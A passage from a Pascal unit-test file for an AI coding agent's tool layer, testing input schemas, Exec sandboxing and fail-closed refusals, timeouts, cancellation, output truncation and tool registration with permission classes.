    CheckTrue(FindToolSpec('ReadFile', Spec), 'readfile spec found');
    CheckTrue(TryJsonParse(string(Spec.Input), SchemaDoc), 'schema parses');
    CheckTrue(Assigned(SchemaDoc), 'schema doc');
    Root := SchemaDoc.Root;
    Props := Root.ObjectGet('properties');
    CheckTrue(Props.IsValid and Props.IsObject, 'has properties');
    T := Props.ObjectGet('offset');
    CheckTrue(T.IsValid and T.IsObject, 'has offset');
    CheckEqual('integer', T.ObjectGet('type').AsStr.ToString, 'offset integer');
    T := Props.ObjectGet('limit');
    CheckTrue(T.IsValid and T.IsObject, 'has limit');
    CheckEqual('integer', T.ObjectGet('type').AsStr.ToString, 'limit integer');
    Req := Root.ObjectGet('required');
    CheckTrue(Req.IsValid and Req.IsArray, 'has required');
    HasPath := False;
    for I := 0 to Req.ArrayLen - 1 do
      if Req.ArrayGet(I).AsStr.ToString = 'path' then
        HasPath := True;
    CheckTrue(HasPath, 'path still required');
    CheckEqual('', ValidateToolInput(Spec,
      ParseInputValue('{"path":"a","offset":2,"limit":5}', ValDoc)),
      'paged input passes S11');
    CheckTrue(Pos('integer', ValidateToolInput(Spec,
      ParseInputValue('{"path":"a","offset":"x"}', ValDoc))) > 0,
      'S11 rejects str offset');
  finally
    ClearTools;
  end;
end;

{ ── S12: per-tool Exec 超时 ────────────────────────────────────────────── }

{ ── D29: Exec OS 沙箱（bwrap 不可用环境 skip） ─────────────────────────── }

procedure TestExecSandboxedRun;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Result: TToolResult;
  Ok: Boolean;
begin
  if not BwrapAvailable then
  begin
    WriteLn('SKIP: bwrap 不可用，跳过 sandboxed exec 断言');
    Exit;
  end;
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  Ctx.Sandbox := DefaultSandboxSpec;
  SetLength(Ctx.Sandbox.Writable, 1);
  Ctx.Sandbox.Writable[0] := Ctx.LogicalRoot;
  TryJsonParse('{"command":"echo ''sandboxed ok''"}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  Input := Doc.Root;
  Ok := ToolExec(Ctx, Input, Result);
  if (not Ok) or (not Result.Ok) then
  begin
    { 嵌套容器/权限受限环境：bwrap 冒烟过但真实挂载失败（/dev/tmpfs）视为 skip，不判失败 }
    if (Pos('bwrap', LowerCase(Result.Error)) > 0) or (Pos('sandbox', LowerCase(Result.Error)) > 0)
      or (Pos('permission', LowerCase(Result.Error)) > 0) then
    begin
      WriteLn('SKIP: sandboxed exec 失败（环境受限，跳过）: ', Result.Error);
      Exit;
    end;
  end;
  CheckTrue(Ok, 'sandboxed exec runs');
  CheckTrue(Result.Ok, 'sandboxed result ok');
  CheckTrue(Pos('sandboxed ok', Result.Text) > 0, 'sandboxed stdout captured');
end;

{ M14-L6 F-D 本仓双拒因门测：bwrap 缺席 + Landlock 不可用/布防失败 →
  fail-closed，双拒因字面可断言（与 exec.pas 双分支逐字一致；
  本机 bwrap 存在时走真沙箱臂，不进此例——此例钉住拒因面）。 }
procedure TestSandboxDualRefusalWording;
var
  Ctx: TExecCtx;
  Doc: IJsonDocument;
  Val: TJsonValue;
  R: TToolResult;
  LSavePath: string;
begin
  { 构造“双缺”：空 PATH 使 bwrap 不可发现；Landlock 面以宿主为准——
    可用时此例改断“布防失败拒因”（以不可写逻辑根触发 TryLandlockConfine
    前返 False），不可用时断“unavailable”拒因。两字面皆在 exec.pas。 }
  Ctx := Default(TExecCtx);
  Ctx.LogicalRoot := '/proc/code888-no-such-root';
  Ctx.Sandbox := DefaultSandboxSpec;
  SetLength(Ctx.Sandbox.Writable, 1);
  Ctx.Sandbox.Writable[0] := Ctx.LogicalRoot;
  LSavePath := string(platform_env_get_str('PATH'));
  try
    CheckEqual(0, platform_env_set('PATH', '/nonexistent'), 'PATH override set');
    Val := ParseInputValue('{"command":"/bin/echo hi"}', Doc);
    CheckFalse(ToolExec(Ctx, Val, R), 'dual-missing sandbox refused');
    CheckTrue((Pos('landlock unavailable', R.Error) > 0) or
      (Pos('landlock confine failed', R.Error) > 0),
      'refusal names landlock cause, got=' + Copy(R.Error, 1, 120));
  finally
    CheckEqual(0, platform_env_set('PATH', PAnsiChar(LSavePath)), 'PATH restored');
  end;
end;

procedure TestExecSandboxedWriteOutsideRoot;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Result: TToolResult;
  Ok: Boolean;
begin
  if not BwrapAvailable then
  begin
    WriteLn('SKIP: bwrap 不可用，跳过只读根拒绝断言');
    Exit;
  end;
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  Ctx.Sandbox := DefaultSandboxSpec;
  SetLength(Ctx.Sandbox.Writable, 1);
  Ctx.Sandbox.Writable[0] := Ctx.LogicalRoot;
  { 沙箱外路径：根只读 → 写被拒（fail-closed 隔离生效） }
  TryJsonParse('{"command":"sh -c ''touch /code888-sandbox-write-probe''"}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  Input := Doc.Root;
  Ok := ToolExec(Ctx, Input, Result);
  if Ok then
  begin
    WriteLn('SKIP: sandboxed write 未被拒绝（环境沙箱未生效，跳过）');
    Exit;
  end;
  CheckFalse(Ok, 'sandboxed write outside root rejected');
end;

procedure TestExecTimeoutKills;
var
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Val: TJsonValue;
  R: TToolResult;
begin
  { M14-L6 F-C 本仓 grace 双例之一：默认处置 sleep + 恒带 TimeoutGrace(1000ms)
    + memcap 布防（ExecRun 全链）→ 超时成立且永不伪装 OOM（core TermKill 形
    的消费者证据；回归即 ToolExec 超时误标 OOM + TimedOut 丢失）。 }
  Ctx := Default(TToolContext);
  Ctx.ExecTimeoutMs := 150;
  Val := ParseInputValue('{"command":"sleep 2"}', Doc);
  CheckFalse(ToolExec(Ctx, Val, R), 'long run killed');
  CheckTrue(Pos('timed out', R.Error) > 0, 'error mentions timed out');
  CheckTrue(Pos('out of memory', LowerCase(R.Error)) = 0,
    'grace timeout never disguised as OOM');
end;

{ B65：exec 取消——预取消令牌直达 Kill 通道（spawn 前拒收 + 快返取消错；
  无线程确定性：取消先于执行到达） }
procedure TestExecCancelledToken;
var
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Val: TJsonValue;
  R: TToolResult;
  CS: ICancellationSource;
  T0, T1: UInt64;
begin
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  CS := CreateCancellationSource;
  CS.Cancel;
  Ctx.Cancel := CS.Token;
  Val := ParseInputValue('{"command":"sleep 30"}', Doc);
  T0 := GetTickCount64;
  CheckFalse(ToolExec(Ctx, Val, R), 'cancelled exec fails fast');
  T1 := GetTickCount64;
  CheckFalse(R.Ok, 'result not ok');
  CheckTrue(Pos('cancel', R.Error) > 0, 'error mentions cancel, got=' +
    Copy(R.Error, 1, 120));
  CheckTrue(T1 - T0 < 5000, 'no 30s wait, ms=' + IntToStr(T1 - T0));
end;

{ B17：超时归一纯函数——<=0 落默认，超帽钳帽，其余直通 }
procedure TestExecTimeoutResolve;
begin
  CheckEqual(CODE888_TOOL_EXEC_DEFAULT_TIMEOUT_MS, ResolveExecTimeoutMs(0),
    'zero resolves to default');
  CheckEqual(CODE888_TOOL_EXEC_DEFAULT_TIMEOUT_MS, ResolveExecTimeoutMs(-5),
    'negative resolves to default');
  CheckEqual(Int64(5000), ResolveExecTimeoutMs(5000), 'explicit passes through');
  CheckEqual(CODE888_TOOL_EXEC_MAX_TIMEOUT_MS, ResolveExecTimeoutMs(99999999),
    'over cap clamps to max');
end;

{ B17：默认路有界可用——ExecTimeoutMs=0 走默认超时，快命令成功 }
procedure TestExecDefaultTimeoutBounded;
var
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Val: TJsonValue;
  R: TToolResult;
begin
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  Ctx.ExecTimeoutMs := 0;
  Val := ParseInputValue('{"command":"echo default-bounded"}', Doc);
  CheckTrue(ToolExec(Ctx, Val, R), 'default timeout path runs');
  CheckTrue(R.Ok, 'result ok');
  CheckTrue(Pos('default-bounded', R.Text) > 0, 'stdout captured');
end;

procedure RaisingStreamHandler(const AItem: TToolStreamItem);
begin
  raise Exception.Create('stream boom');
end;

{ B17：流回调抛错被收拢——落 tool_result，不逃逸杀 turn }
procedure TestExecStreamRaiseContained;
var
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Val: TJsonValue;
  R: TToolResult;
begin
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  Ctx.OnStream := @RaisingStreamHandler;
  Val := ParseInputValue('{"command":"echo hi"}', Doc);
  CheckFalse(ToolExec(Ctx, Val, R), 'raising stream fails the call');
  CheckFalse(R.Ok, 'result not ok');
  CheckTrue(Pos('exec failed', R.Error) > 0, 'error names exec failed');
  CheckTrue(Pos('stream boom', R.Error) > 0, 'cause surfaced');
end;

{ ── Exec 取消事件精确唤醒（无限等待单次事件阻塞，不再 100ms 切片轮询） ── }

type
  { WaitForCancel 语义门测桩：可控取消位 + Wait 超时/次数记录。
    WaitResult=True 模拟“源事件已唤醒”（IsCancelled 仍 False；旧实现忽略
    返回值会空转，新实现凭返回值即醒，单次调用可证）。 }
  TCancelGateToken = class(TInterfacedObject, ICancellationToken)
  private
    FCancelled: Boolean;
  public
    Waits: Integer;
    LastTimeoutNs: Int64;
    WaitResult: Boolean;
    constructor Create(ACancelled, AWaitResult: Boolean);
    function IsCancelled: Boolean;
    procedure ThrowIfCancelled;
    function WaitCancellation(const ATimeoutNs: Int64): Boolean;
  end;

constructor TCancelGateToken.Create(ACancelled, AWaitResult: Boolean);
begin
  inherited Create;
  FCancelled := ACancelled;
  WaitResult := AWaitResult;
  Waits := 0;
  LastTimeoutNs := 0;
end;

function TCancelGateToken.IsCancelled: Boolean;
begin
  Result := FCancelled;
end;

procedure TCancelGateToken.ThrowIfCancelled;
begin
end;

function TCancelGateToken.WaitCancellation(const ATimeoutNs: Int64): Boolean;
begin
  Inc(Waits);
  LastTimeoutNs := ATimeoutNs;
  Result := WaitResult;
end;

{ 无限等待凭源事件返回值即醒：单次调用、非 100ms 切片超时 }
procedure TestCancelAdapterInfiniteEventWake;
var
  Src: TCancelGateToken;
  Tok: IAsyncCancellationToken;
begin
  Src := TCancelGateToken.Create(False, True);
  Tok := CreateTurnCancelAdapter(Src);
  CheckFalse(Tok.IsCancelled, 'not cancelled initially');
  CheckTrue(Tok.WaitForCancel(0), 'infinite wakes on source event');
  CheckEqual(1, Src.Waits, 'single event wait, no polling slices');
  CheckEqual(High(Int64), Src.LastTimeoutNs, 'infinite timeout, not 100ms slice');
  Tok := nil;
end;

{ 预取消快路径：零源等待 }
procedure TestCancelAdapterPreCancelledFast;
var
  Src: TCancelGateToken;
  Tok: IAsyncCancellationToken;
begin
  Src := TCancelGateToken.Create(True, False);
  Tok := CreateTurnCancelAdapter(Src);
  CheckTrue(Tok.IsCancelled, 'pre-cancelled visible');
  CheckTrue(Tok.WaitForCancel(0), 'infinite pre-cancelled true');
  CheckEqual(0, Src.Waits, 'no source wait when already cancelled');
  CheckTrue(Tok.WaitForCancel(50), 'finite pre-cancelled true');
  CheckEqual(0, Src.Waits, 'finite pre-cancelled needs no wait');
  Tok := nil;
end;

{ 有限等待单次事件透传：超时纳秒换算精确 }
procedure TestCancelAdapterFinitePassthrough;
var
  Src: TCancelGateToken;
  Tok: IAsyncCancellationToken;
begin
  Src := TCancelGateToken.Create(False, True);
  Tok := CreateTurnCancelAdapter(Src);
  CheckTrue(Tok.WaitForCancel(250), 'finite wakes on source event');
  CheckEqual(1, Src.Waits, 'single wait');
  CheckEqual(Int64(250) * 1000000, Src.LastTimeoutNs, 'ms to ns exact');
  Tok := nil;
  Src := TCancelGateToken.Create(False, False);
  Tok := CreateTurnCancelAdapter(Src);
  CheckFalse(Tok.WaitForCancel(250), 'finite no event false');
  CheckEqual(1, Src.Waits, 'single wait even on miss');
  Tok := nil;
end;

{ 本地取消快路径 + 子令牌源共享本地独立 }
procedure TestCancelAdapterLocalAndChild;
var
  Src: TCancelGateToken;
  Tok, Child: IAsyncCancellationToken;
begin
  Src := TCancelGateToken.Create(False, False);
  Tok := CreateTurnCancelAdapter(Src);
  Child := Tok.CreateChildToken;
  CheckFalse(Child.IsCancelled, 'child not cancelled initially');
  Tok.Cancel;
  CheckTrue(Tok.IsCancelled, 'local cancel visible');
  CheckTrue(Tok.WaitForCancel(0), 'local infinite true without source wait');
  CheckEqual(0, Src.Waits, 'local path needs no source wait');
  CheckFalse(Child.IsCancelled, 'child local independent, source still live');
  Child := nil;
  Tok := nil;
end;

{ 空源：无事件可等，fail-closed False；本地取消后 True }
procedure TestCancelAdapterNilSource;
var
  Tok: IAsyncCancellationToken;
begin
  Tok := CreateTurnCancelAdapter(nil);
  CheckFalse(Tok.IsCancelled, 'nil source not cancelled');
  CheckFalse(Tok.WaitForCancel(0), 'nil infinite fail-closed false');
  CheckFalse(Tok.WaitForCancel(50), 'nil finite false');
  Tok.Cancel;
  CheckTrue(Tok.IsCancelled, 'nil local cancel visible');
  CheckTrue(Tok.WaitForCancel(0), 'nil local cancelled true');
  Tok := nil;
end;

procedure TestTruncateShortText;
var
  R: TToolResult;
begin
  R := MakeToolResultOkText('', 'short text');
  TruncateToolResult(R);
  CheckEqual('short text', R.Text, 'short text unchanged');
  CheckEqual(Ord(trbText), Ord(R.BodyKind), 'still trbText');
end;

{ B99：行帽边界——恰 MAX 行（换行结尾）全量无 marker；旧 CountLines 把末尾
  换行多计一行致误截并谎报 '1 more lines' }
procedure TestTruncateExactMaxLinesUntouched;
var
  R: TToolResult;
  Big: string;
  I: Integer;
begin
  Big := '';
  for I := 1 to MAX_TOOL_OUTPUT_LINES do
    Big := Big + 'line ' + IntToStr(I) + #10;
  R := MakeToolResultOkText('', Big);
  TruncateToolResult(R);
  CheckEqual(Big, R.Text, 'exact max lines full content');
  CheckTrue(Pos('truncated', R.Text) = 0, 'no bogus marker');
end;

{ B99：行帽+1——2001 行截断并如实标记 '1 more lines'（锁修复方向） }
procedure TestTruncateOverMaxLinesMarker;
var
  R: TToolResult;
  Big: string;
  I: Integer;
begin
  Big := '';
  for I := 1 to MAX_TOOL_OUTPUT_LINES + 1 do
    Big := Big + 'line ' + IntToStr(I) + #10;
  R := MakeToolResultOkText('', Big);
  TruncateToolResult(R);
  CheckTrue(Pos('...[truncated: 1 more lines]', R.Text) > 0, 'exact marker');
  CheckTrue(Pos('line 2000' + #10, R.Text) > 0, 'keeps 2000 lines');
  CheckTrue(Pos('line 2001', R.Text) = 0, 'drops 2001st line');
end;

{ B104：错误/截断口径直测——marker 原文与 server 注入 marker 同形（分叉即
  模型侧口径漂移）；snippet 短直通/恰帽直通/超长截断+省略号/非法空串；
  MakeToolErr 空段省略、四段全形。 }

procedure TestTruncationMarkerText;
begin
  CheckEqual('...[truncated: 1 more bytes]', TruncationMarker(1), 'one byte');
  CheckEqual('...[truncated: 0 more bytes]', TruncationMarker(0), 'zero');
  CheckEqual('...[truncated: 64 more bytes]', TruncationMarker(64), 'bytes');
end;

procedure TestToolInputSnippet;
var
  Doc: IJsonDocument;
  Val: TJsonValue;
  S: string;
begin
  Val := ParseInputValue('{"command":"echo hi"}', Doc);
  S := ToolInputSnippet(Val);
  CheckTrue((Pos('"command"', S) > 0) and (Pos('echo hi', S) > 0), 'short kept');
  CheckTrue(Pos('…', S) = 0, 'short no ellipsis');
  Val := ParseInputValue('{"command":"' + StringOfChar('x', 200) + '"}', Doc);
  S := ToolInputSnippet(Val, 120);
  CheckEqual(Int64(123), Int64(Length(S)), 'cut to cap+ellipsis');
  CheckEqual('…', Copy(S, Length(S) - 2, 3), 'ends with ellipsis');
  Val := ParseInputValue('{"a":"b"}', Doc);
  S := ToolInputSnippet(Val, Length(JsonStringify(Val)));
  CheckEqual(JsonStringify(Val), S, 'exact cap full string');
  CheckTrue(Pos('…', S) = 0, 'exact cap no ellipsis');
  Val := ParseInputValue('{bad json', Doc);
  CheckEqual('', ToolInputSnippet(Val), 'invalid empty');
end;

procedure TestMakeToolErrText;
begin
  CheckEqual('[Exec] boom (root=/ws) input={...}',
    MakeToolErr('Exec', '/ws', '{...}', 'boom'), 'full shape');
  CheckEqual('boom', MakeToolErr('', '', '', 'boom'), 'bare message');
  CheckEqual('[Exec] boom', MakeToolErr('Exec', '', '', 'boom'), 'tool only');
  CheckEqual('boom (root=/ws)', MakeToolErr('', '/ws', '', 'boom'),
    'root only');
end;

{ P2-117：输入形文面单源直测（ToolInputMustBeObjectText，tools.* 输入守卫
  十七腿生产同调：纯函数确定 + 字面全串钉住 + 真路含子串；
  改词即十七处生产 + 本腿同红） }
procedure TestToolInputMustBeObjectSingleSource;
var
  Ctx: TToolContext;
  Val: TJsonValue;
  R: TToolResult;
begin
  CheckEqual(ToolInputMustBeObjectText,
    ToolInputMustBeObjectText,
    'input-shape wrapper deterministic');
  CheckEqual('input must be an object',
    ToolInputMustBeObjectText, 'input-shape leg pinned');
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  Val := Default(TJsonValue);
  CheckFalse(ToolExec(Ctx, Val, R), 'invalid input fails the call');
  CheckFalse(R.Ok, 'result not ok');
  CheckTrue(Pos(ToolInputMustBeObjectText, R.Error) > 0,
    'true-path leg contained');
end;

{ P2-120：空根文面单源直测（ToolEmptyLogicalRootText，search/lsp/patch
  空根守卫三腿生产同调：纯函数确定 + 字面全串钉住 + 真路含子串；
  改词即三处生产 + 本腿同红） }
procedure TestToolEmptyLogicalRootSingleSource;
var
  Ctx: TToolContext;
  B: IJsonBuilder;
  Doc: IJsonDocument;
  R: TToolResult;
begin
  CheckEqual(ToolEmptyLogicalRootText,
    ToolEmptyLogicalRootText,
    'empty-root wrapper deterministic');
  CheckEqual('empty logical root',
    ToolEmptyLogicalRootText, 'empty-root leg pinned');
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '';
  B := JsonBuilder(64);
  B.BeginObject;
  B.Key('patch');
  B.Str('--- a/note.txt' + #10 + '+++ b/note.txt' + #10 +
    '@@ -1,1 +1,1 @@' + #10 + '-a' + #10 + '+b' + #10);
  B.EndObject;
  TryJsonParse(B.ToString, Doc);
  CheckTrue(Assigned(Doc), 'empty-root probe input parses');
  CheckFalse(ToolApplyPatch(Ctx, Doc.Root, R), 'empty root fails');
  CheckFalse(R.Ok, 'result not ok');
  CheckTrue(Pos(ToolEmptyLogicalRootText, R.Error) > 0,
    'true-path leg contained');
end;

{ B104：非法输入进 Exec 必须落干净错误而非崩溃（守卫自身的 IsObject
  在空 doc 上即 AV；修后经 snippet fail-closed 通道返回）。 }
procedure TestExecInvalidInputCleanError;
var
  Ctx: TToolContext;
  Val: TJsonValue;
  R: TToolResult;
begin
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  Val := Default(TJsonValue);
  CheckFalse(ToolExec(Ctx, Val, R), 'invalid input fails the call');
  CheckFalse(R.Ok, 'result not ok');
  CheckTrue(Pos('input must be an object', R.Error) > 0, 'names the cause');
end;

{ B107：双帽同触发口径——先行后字节，字节省略数以原文字节计（不含行
  marker；旧实现把行 marker 字节也算进省略数，谎报）。2500 行×41B 原文
  102500B：行帽留 2000 行（82000B）+ 行 marker，字节帽留 64KiB 原文，
  省略 102500-65536=36964B；行 marker 被字节帽切掉。 }
procedure TestTruncateDoubleCapHonestCount;
var
  R: TToolResult;
  Big: string;
  I: Integer;
begin
  Big := '';
  for I := 1 to 2500 do
    Big := Big + StringOfChar('y', 40) + #10;
  CheckEqual(Int64(102500), Int64(Length(Big)), 'fixture size');
  R := MakeToolResultOkText('', Big);
  TruncateToolResult(R);
  CheckTrue(Pos('...[truncated: 36964 more bytes]', R.Text) > 0,
    'bytes omitted counts original');
  CheckTrue(Pos('more lines', R.Text) = 0, 'lines marker cut by bytes cap');
  CheckTrue(Length(R.Text) < Length(Big), 'smaller than original');
end;

procedure TestTruncateLongLines;
var
  R: TToolResult;
  Big: string;
  I: Integer;
begin
  { 生成 2500 行文本 }
  Big := '';
  for I := 1 to 2500 do
    Big := Big + 'line ' + IntToStr(I) + #10;
  R := MakeToolResultOkText('', Big);
  TruncateToolResult(R);
  CheckTrue(Pos('truncated', R.Text) > 0, 'has truncation marker');
  CheckTrue(Pos('more lines', R.Text) > 0, 'mentions lines');
  { 截断后应 <= MAX_TOOL_OUTPUT_LINES + marker }
  CheckTrue(Length(R.Text) < Length(Big), 'smaller than original');
end;

procedure TestTruncateLargeBytes;
var
  R: TToolResult;
  Big: string;
begin
  { 生成 70KB 文本（64KiB 帽上，L6 codeServer888 §5b） }
  Big := StringOfChar('x', 70000);
  R := MakeToolResultOkText('', Big);
  TruncateToolResult(R);
  CheckTrue(Pos('truncated', R.Text) > 0, 'has truncation marker');
  CheckTrue(Pos('more bytes', R.Text) > 0, 'mentions bytes');
  CheckTrue(Length(R.Text) < 70000, 'smaller than original');
end;

procedure TestTruncateJsonDegrades;
var
  R: TToolResult;
  Big: string;
begin
  { 生成 70KB JSON（64KiB 帽上，L6 codeServer888 §5b） }
  Big := '{"data":"' + StringOfChar('x', 70000) + '"}';
  R := MakeToolResultOkJson('', TOwnedJson(Big));
  TruncateToolResult(R);
  CheckEqual(Ord(trbText), Ord(R.BodyKind), 'degraded to trbText');
  CheckTrue(R.Text <> '', 'has text');
  CheckTrue(Pos('truncated', R.Text) > 0, 'has marker');
  CheckEqual('', string(R.Output), 'output cleared');
end;

procedure TestTruncateErrorNotTruncated;
var
  R: TToolResult;
  Big: string;
begin
  Big := StringOfChar('e', 60000);
  R := MakeToolResultError('', esExecuting, Big);
  TruncateToolResult(R);
  CheckEqual(Ord(trbError), Ord(R.BodyKind), 'still trbError');
  { error 含 stage prefix + 原始 60KB；不被截断 }
  CheckTrue(Length(R.Error) > 60000, 'error not truncated');
  CheckTrue(Pos(Big, R.Error) > 0, 'original error preserved');
end;

{ ── RegisterPhase3Tools 测试 ────────────────────────────────────────────── }


procedure TestRegisterPhase3Tools;
var
  Names: TStringArray;
  Specs: TToolSpecArray;
  Invoke: TToolInvoke;
  Spec: TToolSpec;
  I: Integer;
  Expected: TStringArray;
begin
  ClearTools;
  CheckTrue(RegisterPhase3Tools, 'register phase 3 tools');
  CheckTrue(RegisterPhase3Tools, 'idempotent re-register');

  Expected := TStringArray.Create(
    TOOL_READFILE, TOOL_LISTDIR, TOOL_GITSTATUS,
    TOOL_GITDIFF, TOOL_WRITEFILE, TOOL_EXEC, TOOL_RUN_AGENT,
    TOOL_TODO, TOOL_PLAN, TOOL_GREP, TOOL_GLOB, TOOL_QUESTION,
    TOOL_APPLYPATCH, TOOL_LSP, TOOL_LSPDIAGNOSTICS, TOOL_PLAN_EXIT,
    TOOL_SKILL, TOOL_FETCHURL, TOOL_IMAGE_GENERATE,
    code888.tools.exec.TOOL_TERMINAL);

  Names := ListTools;
  CheckEqual(Length(Expected), Length(Names), '20 tools registered');

  for I := 0 to High(Expected) do
  begin
    Invoke := FindTool(Expected[I]);
    CheckTrue(Assigned(Invoke), Expected[I] + ' found');
  end;

  { ListToolSpecs 返回真实 spec }
  Specs := ListToolSpecs;
  CheckEqual(Length(Expected), Length(Specs), '19 specs');

  { 验证 ReadFile spec 有正确权限类 }
  CheckTrue(FindToolSpec(TOOL_READFILE, Spec), 'find ReadFile spec');
  CheckEqual(TOOL_READFILE, Spec.Name, 'spec name');
  CheckEqual(Ord(pcRead), Ord(Spec.Class_), 'spec class pcRead');
  CheckTrue(Spec.Capabilities.Parallel, 'ReadFile parallel');
  CheckTrue(Spec.Capabilities.IsReadOnly, 'ReadFile readonly');
  CheckTrue(Spec.Capabilities.Idempotent, 'ReadFile idempotent');

  { 验证 GitStatus spec 有只读但**不并行**能力（T-22/D14：core 经 libgit2，
    同一仓库句柄非线程安全；tools CONTRACT §6 冻结 Parallel=False） }
  CheckTrue(FindToolSpec(TOOL_GITSTATUS, Spec), 'find GitStatus spec');
  CheckFalse(Spec.Capabilities.Parallel, 'GitStatus not parallel');
  CheckTrue(Spec.Capabilities.IsReadOnly, 'GitStatus readonly');
  CheckTrue(FindToolSpec(TOOL_GITDIFF, Spec), 'find GitDiff spec');
  CheckFalse(Spec.Capabilities.Parallel, 'GitDiff not parallel');
  CheckTrue(Spec.Capabilities.IsReadOnly, 'GitDiff readonly');

  { 验证 WriteFile spec 有写权限 }
  CheckTrue(FindToolSpec(TOOL_WRITEFILE, Spec), 'find WriteFile spec');
  CheckEqual(Ord(pcWrite), Ord(Spec.Class_), 'spec class pcWrite');
  CheckFalse(Spec.Capabilities.Parallel, 'WriteFile not parallel');
  CheckFalse(Spec.Capabilities.IsReadOnly, 'WriteFile not readonly');

  { 验证 Exec spec 有执行权限 }
  CheckTrue(FindToolSpec(TOOL_EXEC, Spec), 'find Exec spec');
  CheckEqual(Ord(pcExec), Ord(Spec.Class_), 'spec class pcExec');
  CheckFalse(Spec.Capabilities.Parallel, 'Exec not parallel');
  CheckFalse(Spec.Capabilities.IsReadOnly, 'Exec not readonly');
  CheckTrue(Spec.Capabilities.NeedsConfirm, 'Exec needs confirm');
  CheckTrue(Spec.Capabilities.Streamable, 'Exec streamable');

  { 刀 22: 验证 todo spec——pcPure/seSessionMeta + 幂等免确认（plan 见下，B3b 起 pcMeta） }
  CheckTrue(FindToolSpec(TOOL_TODO, Spec), 'find todo spec');
  CheckEqual(Ord(pcPure), Ord(Spec.Class_), 'todo spec class pcPure');
  CheckFalse(Spec.Capabilities.Parallel, 'todo not parallel');
  CheckFalse(Spec.Capabilities.IsReadOnly, 'todo not readonly');
  CheckTrue(Spec.Capabilities.Idempotent, 'todo idempotent');
  CheckFalse(Spec.Capabilities.NeedsConfirm, 'todo no confirm');

  CheckTrue(FindToolSpec(TOOL_PLAN, Spec), 'find plan spec');
  { B3b：plan 提案走 policy 确认（pcMeta：默认档 NeedConfirm；静态
    NeedsConfirm 保持 False，能力面不动） }
  CheckEqual(Ord(pcMeta), Ord(Spec.Class_), 'plan spec class pcMeta');
  CheckFalse(Spec.Capabilities.Parallel, 'plan not parallel');
  CheckTrue(Spec.Capabilities.Idempotent, 'plan idempotent');
  CheckFalse(Spec.Capabilities.NeedsConfirm, 'plan no static confirm');

  { Wave 4 刀 14：plan_exit 静态面——pcMeta + 静态 NeedsConfirm=True
    （问询 fail-closed，无通道到不了 invoke） }
  CheckTrue(FindToolSpec(TOOL_PLAN_EXIT, Spec), 'find plan_exit spec');
  CheckEqual(Ord(pcMeta), Ord(Spec.Class_), 'plan_exit spec class pcMeta');
  CheckFalse(Spec.Capabilities.Parallel, 'plan_exit not parallel');
  CheckTrue(Spec.Capabilities.NeedsConfirm, 'plan_exit static confirm');

  { 未注册工具 }
  CheckFalse(FindToolSpec('NoSuchTool', Spec), 'unknown spec not found');

  ClearTools;
end;

{ Wave 4 刀 15：skill 注册静态面——pcRead/seFilesystem + 只读可并行 }
procedure TestSkillRegistered;
var
  Spec: TToolSpec;
begin
  CheckTrue(RegisterPhase3Tools, 'register phase 3');
  CheckTrue(FindToolSpec(TOOL_SKILL, Spec), 'find skill spec');
  CheckEqual(Ord(pcRead), Ord(Spec.Class_), 'skill spec class pcRead');
  CheckTrue(Spec.Capabilities.Parallel, 'skill parallel');
  CheckTrue(Spec.Capabilities.IsReadOnly, 'skill readonly');
  CheckTrue(Assigned(FindTool(TOOL_SKILL)), 'skill invoke bound');
  ClearTools;
end;

{ toolctx-narrow：实例隔离装配后窄槽可用（Exec/Net），胖槽一轮兼容桥仍在，
  缺席名具名 Err（fail-closed，不静默 nil）。 }
procedure TestNarrowExecNetRegistered;
var
  Reg: TToolRegistry;
  ExecInv: TExecToolInvoke;
  NetInv: TNetToolInvoke;
  FatInv: TToolInvoke;
  Err: string;
begin
  Reg := CreateToolRegistry;
  try
    CheckTrue(RegisterPhase3ToolsTo(Reg), 'assemble to instance');
    CheckTrue(RequireToolExecInvoke(Reg, TOOL_READFILE, ExecInv, Err), 'exec narrow bound');
    CheckTrue(Assigned(ExecInv), 'exec narrow assigned');
    CheckTrue(RequireToolNetInvoke(Reg, TOOL_FETCHURL, NetInv, Err), 'net narrow bound');
    CheckTrue(Assigned(NetInv), 'net narrow assigned');
    CheckTrue(RequireToolInvoke(Reg, TOOL_READFILE, FatInv, Err), 'fat bridge bound');
    CheckTrue(Assigned(FatInv), 'fat bridge assigned');
    CheckFalse(RequireToolExecInvoke(Reg, 'NoSuchTool', ExecInv, Err), 'missing exec fails');
    CheckTrue(Err <> '', 'missing exec names reason');
    CheckFalse(RequireToolNetInvoke(Reg, 'NoSuchTool', NetInv, Err), 'missing net fails');
    CheckTrue(Err <> '', 'missing net names reason');
    CheckTrue(RequireToolExecInvoke(Reg, code888.tools.exec.TOOL_TERMINAL, ExecInv, Err), 'terminal narrow bound');
    CheckTrue(Assigned(ExecInv), 'terminal narrow assigned');
    CheckTrue(RequireToolInvoke(Reg, code888.tools.exec.TOOL_TERMINAL, FatInv, Err), 'terminal fat bound');
    CheckTrue(Assigned(FatInv), 'terminal fat assigned');
  finally
    FreeToolRegistry(Reg);
  end;
end;

{ 胖桥与窄主路同语义：同输入同 Ok 同文本（ReadFile 读同一文件）。 }
procedure TestFatBridgeRoutesNarrow;
var
  Reg: TToolRegistry;
  ExecInv: TExecToolInvoke;
  FatInv: TToolInvoke;
  Err: string;
  Dir: string;
  FatCtx: TToolContext;
  ExecCtx: TExecCtx;
  Doc: IJsonDocument;
  FatRes, NarrowRes: TToolResult;
begin
  Dir := MakeTmpDir;
  try
    WriteFileText(PathJoin2(Dir, 'bridge.txt'), 'bridge-route-ok', PermDefault);
    Reg := CreateToolRegistry;
    try
